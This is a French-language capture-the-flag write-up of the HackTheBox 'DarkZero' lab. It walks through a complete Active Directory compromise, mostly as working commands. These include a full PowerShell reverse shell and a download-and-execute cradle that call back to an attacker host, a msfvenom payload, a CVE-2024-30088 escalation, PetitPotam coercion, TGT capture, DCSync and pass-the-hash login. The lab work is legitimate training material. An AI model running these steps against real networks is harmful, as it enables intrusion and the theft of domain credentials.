# HackTheBox — DarkZero | Writeup Complet

**Difficulté :** Insane  
**OS :** Windows  
**Tags :** Active Directory, MSSQL Linked Servers, CVE-2024-30088, TGT Delegation, Cross-Forest, DCSync  

---

## Table des matières

1. [Reconnaissance](#1-reconnaissance)
2. [Accès initial — MSSQL Linked Server](#2-accès-initial--mssql-linked-server)
3. [Foothold sur DC02 — Reverse Shell](#3-foothold-sur-dc02--reverse-shell)
4. [Privilege Escalation sur DC02 — CVE-2024-30088](#4-privilege-escalation-sur-dc02--cve-2024-30088)
5. [Dump des hashs locaux de DC02](#5-dump-des-hashs-locaux-de-dc02)
6. [Énumération des trusts Active Directory](#6-énumération-des-trusts-active-directory)
7. [Coercition d'authentification — Capture du TGT de DC01](#7-coercition-dauthentification--capture-du-tgt-de-dc01)
8. [DCSync sur DC01 — Dump des credentials du domaine](#8-dcsync-sur-dc01--dump-des-credentials-du-domaine)
9. [Accès final — Evil-WinRM sur DC01](#9-accès-final--evil-winrm-sur-dc01)
10. [Résumé de la chaîne d'attaque](#10-résumé-de-la-chaîne-dattaque)

---

## 1. Reconnaissance

### Scan Nmap

```bash
nmap -sC -sV -Pn 10.129.19.84
```

Ports notables :

| Port | Service | Détail |
|------|---------|--------|
| 53 | DNS | Simple DNS Plus |
| 88 | Kerberos | DC → darkzero.htb |
| 389/636 | LDAP/LDAPS | DC01.darkzero.htb |
| 1433 | MSSQL | Microsoft SQL Server 2022 |
| 5985 | WinRM | HTTP |

La machine est un Domain Controller (`DC01.darkzero.htb`) dans le domaine `darkzero.htb`, avec un serveur SQL exposé.

### Vérification SMB

```bash
crackmapexec smb 10.129.19.84 -u john.w -p 'RFulUtONCOL!'
```

Les credentials fournis au départ (`john.w / RFulUtONCOL!`) sont valides sur DC01.

---

## 2. Accès initial — MSSQL Linked Server

### Connexion MSSQL

```bash
impacket-mssqlclient -windows-auth darkzero.htb/john.w:'RFulUtONCOL!'@DC01.darkzero.htb
```

### Énumération des Linked Servers

```sql
EXEC sp_linkedservers;
-- ou
enum_links
```

Résultat : un Linked Server existe vers `DC02.darkzero.ext`.

```
SRV_NAME            Local Login         Remote Login
DC02.darkzero.ext   darkzero\john.w     dc01_sql_svc
```

### Vérification des privilèges sur DC02

```sql
EXEC ('SELECT SYSTEM_USER') AT [DC02.darkzero.ext];
-- dc01_sql_svc

EXEC ('SELECT IS_SRVROLEMEMBER(''sysadmin'')') AT [DC02.darkzero.ext];
-- 1  ← sysadmin !
```

L'utilisateur `dc01_sql_svc` est **sysadmin** sur DC02. On peut activer `xp_cmdshell`.

### Activation de xp_cmdshell

```sql
EXEC ('EXEC sp_configure ''show advanced options'', 1; RECONFIGURE;') AT [DC02.darkzero.ext];
EXEC ('EXEC sp_configure ''xp_cmdshell'', 1; RECONFIGURE;') AT [DC02.darkzero.ext];

-- Vérification
EXEC ('EXEC xp_cmdshell ''whoami''') AT [DC02.darkzero.ext];
-- darkzero-ext\svc_sql
```

---

## 3. Foothold sur DC02 — Reverse Shell

### Création du payload PowerShell

Créer un fichier `shell.ps1` sur Kali :

```powershell
$client = New-Object System.Net.Sockets.TCPClient("10.10.14.93", 4444)
$stream = $client.GetStream()
[byte[]]$bytes = 0..65535|%{0}
while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){
    $data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes, 0, $i)
    $sendback = (iex $data 2>&1 | Out-String)
    $sendback2 = $sendback + "PS> "
    $sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2)
    $stream.Write($sendbyte, 0, $sendbyte.Length)
    $stream.Flush()
}
$client.Close()
```

### Encodage en Base64

```bash
python3 -c "
import base64
cmd = 'IEX(New-Object Net.WebClient).DownloadString(\"http://10.10.14.93/shell.ps1\")'
print(base64.b64encode(cmd.encode('utf-16-le')).decode())
"
```

### Lancer le listener et le serveur HTTP

```bash
# Terminal 1
python3 -m http.server 80 --directory /tmp

# Terminal 2
rlwrap nc -lvnp 4444
```

### Exécution via MSSQL

```sql
EXEC ('EXEC xp_cmdshell ''powershell -enc <BASE64_ENCODE>''') AT [DC02.darkzero.ext];
```

**Résultat :** shell sur DC02 en tant que `darkzero-ext\svc_sql`.

### Alternative — Meterpreter

Générer un payload meterpreter :

```bash
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.10.14.93 LPORT=4444 -f exe -o payload.exe
```

Héberger et transférer via SMB ou HTTP, puis exécuter via xp_cmdshell.

**Important :** Un payload valide fait ~200KB. Si le fichier fait 7KB, il est corrompu — régénérer avec msfvenom.

---

## 4. Privilege Escalation sur DC02 — CVE-2024-30088

### Contexte

`svc_sql` tourne à un niveau `High Integrity` mais n'est pas SYSTEM. On utilise CVE-2024-30088 (AuthZ BasEP) pour escalader.

### Depuis Metasploit

```
use exploit/windows/local/cve_2024_30088_authz_basep
set SESSION <id_session_meterpreter>
set LHOST 10.10.14.93
set LPORT 6666
run
```

Si le message `Session is already elevated` apparaît, la session est déjà SYSTEM — pas besoin d'escalader.

**Résultat :** session meterpreter en tant que `NT AUTHORITY\SYSTEM` sur DC02.

---

## 5. Dump des hashs locaux de DC02

### Depuis meterpreter (SYSTEM)

```
meterpreter > hashdump
```

```
Administrator:500:aad3b435b51404eeaad3b435b51404ee:6963aad8ba1150192f3ca6341355eb49:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:43e27ea2be22babce4fbcff3bc409a9d:::
svc_sql:1103:aad3b435b51404eeaad3b435b51404ee:816ccb849956b531db139346751db65f:::
DC02$:1000:aad3b435b51404eeaad3b435b51404ee:663a13eb19800202721db4225eadc38e:::
```

---

## 6. Énumération des trusts Active Directory

Depuis la session SYSTEM sur DC02, énumérer les trusts avec PowerView ou `nltest` :

```powershell
# Attributs clés du trust
Get-NetTrust
```

Résultat important :

```
trustDirection  : BIDIRECTIONAL
trustPartner    : darkzero.ext
trustAttributes : FOREST_TRANSITIVE
                  CROSS_ORGANIZATION_ENABLE_TGT_DELEGATION
```

**L'attribut `CROSS_ORGANIZATION_ENABLE_TGT_DELEGATION` est critique** — il permet à DC01 (darkzero.htb) d'envoyer des TGTs forwardables vers DC02 (darkzero.ext), ce qui permet de capturer le TGT de DC01$ via coercition d'authentification.

---

## 7. Coercition d'authentification — Capture du TGT de DC01

### Étape 1 — Lancer Rubeus en mode monitor sur DC02 (SYSTEM requis)

Depuis le shell SYSTEM sur DC02 :

```cmd
start /B C:\Users\Public\Rubeus.exe monitor /interval:5 /nowrap
```

> **Important :** Rubeus doit tourner avec des privilèges SYSTEM pour monitorer les tickets d'autres utilisateurs. Sans SYSTEM, l'erreur `You need to have an elevated context` apparaît.

### Étape 2 — Coercer l'authentification de DC01 vers DC02

Depuis Kali, utiliser **Coercer** (MS-EFSR / PetitPotam) :

```bash
coercer coerce \
  -t DC01.darkzero.htb \
  -l DC02.darkzero.ext \
  -u john.w \
  -p 'RFulUtONCOL!' \
  -d darkzero.htb \
  --always-continue
```

> **Note :** Le Print Spooler est désactivé sur DC01, donc PrinterBug/SpoolSample ne fonctionne pas. MS-EFSR (PetitPotam) fonctionne via le pipe `\PIPE\efsrpc`.

**Erreurs normales :**
- `ERROR_BAD_NETPATH` → DC01 a tenté de s'authentifier (authentication coercée avec succès)
- `NO_AUTH_RECEIVED` → Cette fonction spécifique n'a pas déclenché d'auth

### Étape 3 — Récupérer le TGT dans Rubeus

Dans la sortie Rubeus, chercher le ticket :

```
User : DC01$@DARKZERO.HTB
Flags: name_canonicalize, pre_authent, renewable, forwarded, forwardable
Base64EncodedTicket: doIFjDCC...
```

---

## 8. DCSync sur DC01 — Dump des credentials du domaine

### Conversion du ticket

```bash
echo "<BASE64_TICKET>" | base64 -d > dc01.kirbi
impacket-ticketConverter dc01.kirbi dc01.ccache
export KRB5CCNAME=dc01.ccache
```

### DCSync

```bash
impacket-secretsdump 'DC01$'@DC01.darkzero.htb -k -no-pass
```

Résultat :

```
Administrator:500:aad3b435b51404eeaad3b435b51404ee:5917507bdf2ef2c2b0a869a1cba40726:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:64f4771e4c60b8b176c3769300f6f3f7:::
john.w:2603:aad3b435b51404eeaad3b435b51404ee:44b1b5623a1446b5831a7b3a4be3977b:::
DC01$:1000:aad3b435b51404eeaad3b435b51404ee:d02e3fe0986e9b5f013dad12b2350b3a:::
```

Hash Administrator DC01 : `5917507bdf2ef2c2b0a869a1cba40726`

---

## 9. Accès final — Evil-WinRM sur DC01

```bash
evil-winrm -i DC01.darkzero.htb -u Administrator -H 5917507bdf2ef2c2b0a869a1cba40726
```

### Récupération des flags

```powershell
type C:\Users\Administrator\Desktop\user.txt
type C:\Users\Administrator\Desktop\root.txt
```

---

## 10. Résumé de la chaîne d'attaque

```
[Kali] john.w credentials (fournis)
    │
    ▼
[DC01] MSSQL → Linked Server → DC02
    │   dc01_sql_svc est sysadmin sur DC02
    │
    ▼
[DC02] xp_cmdshell → Reverse Shell (svc_sql)
    │
    ▼
[DC02] CVE-2024-30088 → SYSTEM
    │
    ▼
[DC02] Rubeus monitor (SYSTEM requis)
    │
    ▼
[Kali] Coercer (MS-EFSR) → Force DC01 à s'authentifier vers DC02
    │   Possible grâce à CROSS_ORGANIZATION_ENABLE_TGT_DELEGATION
    │
    ▼
[DC02] Rubeus capture TGT de DC01$@DARKZERO.HTB
    │
    ▼
[Kali] ticketConverter kirbi → ccache
    │   secretsdump -k → DCSync sur DC01
    │
    ▼
[DC01] Hash Administrator → Evil-WinRM → SYSTEM + flags
```

---

## Outils utilisés

| Outil | Usage |
|-------|-------|
| nmap | Reconnaissance |
| crackmapexec | Énumération SMB |
| impacket-mssqlclient | Connexion MSSQL + Linked Servers |
| msfvenom | Génération payload meterpreter |
| Metasploit multi/handler | Réception sessions |
| CVE-2024-30088 (msf) | Privilege Escalation → SYSTEM |
| Rubeus | Monitoring TGTs Kerberos |
| Coercer | Coercition d'authentification MS-EFSR |
| impacket-ticketConverter | Conversion kirbi → ccache |
| impacket-secretsdump | DCSync |
| evil-winrm | Accès final |

---

## Points clés / Pièges à éviter

1. **Print Spooler désactivé sur DC01** → SpoolSample/printerbug ne fonctionnent pas. Utiliser Coercer qui teste plusieurs protocoles.

2. **Rubeus nécessite SYSTEM** pour monitorer les tickets d'autres utilisateurs. Sans SYSTEM, l'erreur `elevated context` apparaît.

3. **Payload meterpreter corrompu** → msfvenom avec le mauvais framework génère un exe de 7KB. Un payload valide fait ~200KB.

4. **L'attribut `CROSS_ORGANIZATION_ENABLE_TGT_DELEGATION`** est la condition sine qua non de cette attaque. Sans cet attribut sur le trust, la coercition ne produirait pas de TGT utilisable.

5. **Timing** → Les tickets Kerberos expirent. Ne pas tarder entre la capture du TGT et le DCSync.

6. **DC02 est dans darkzero.ext, pas darkzero.htb** → Bien distinguer les deux domaines lors des commandes.
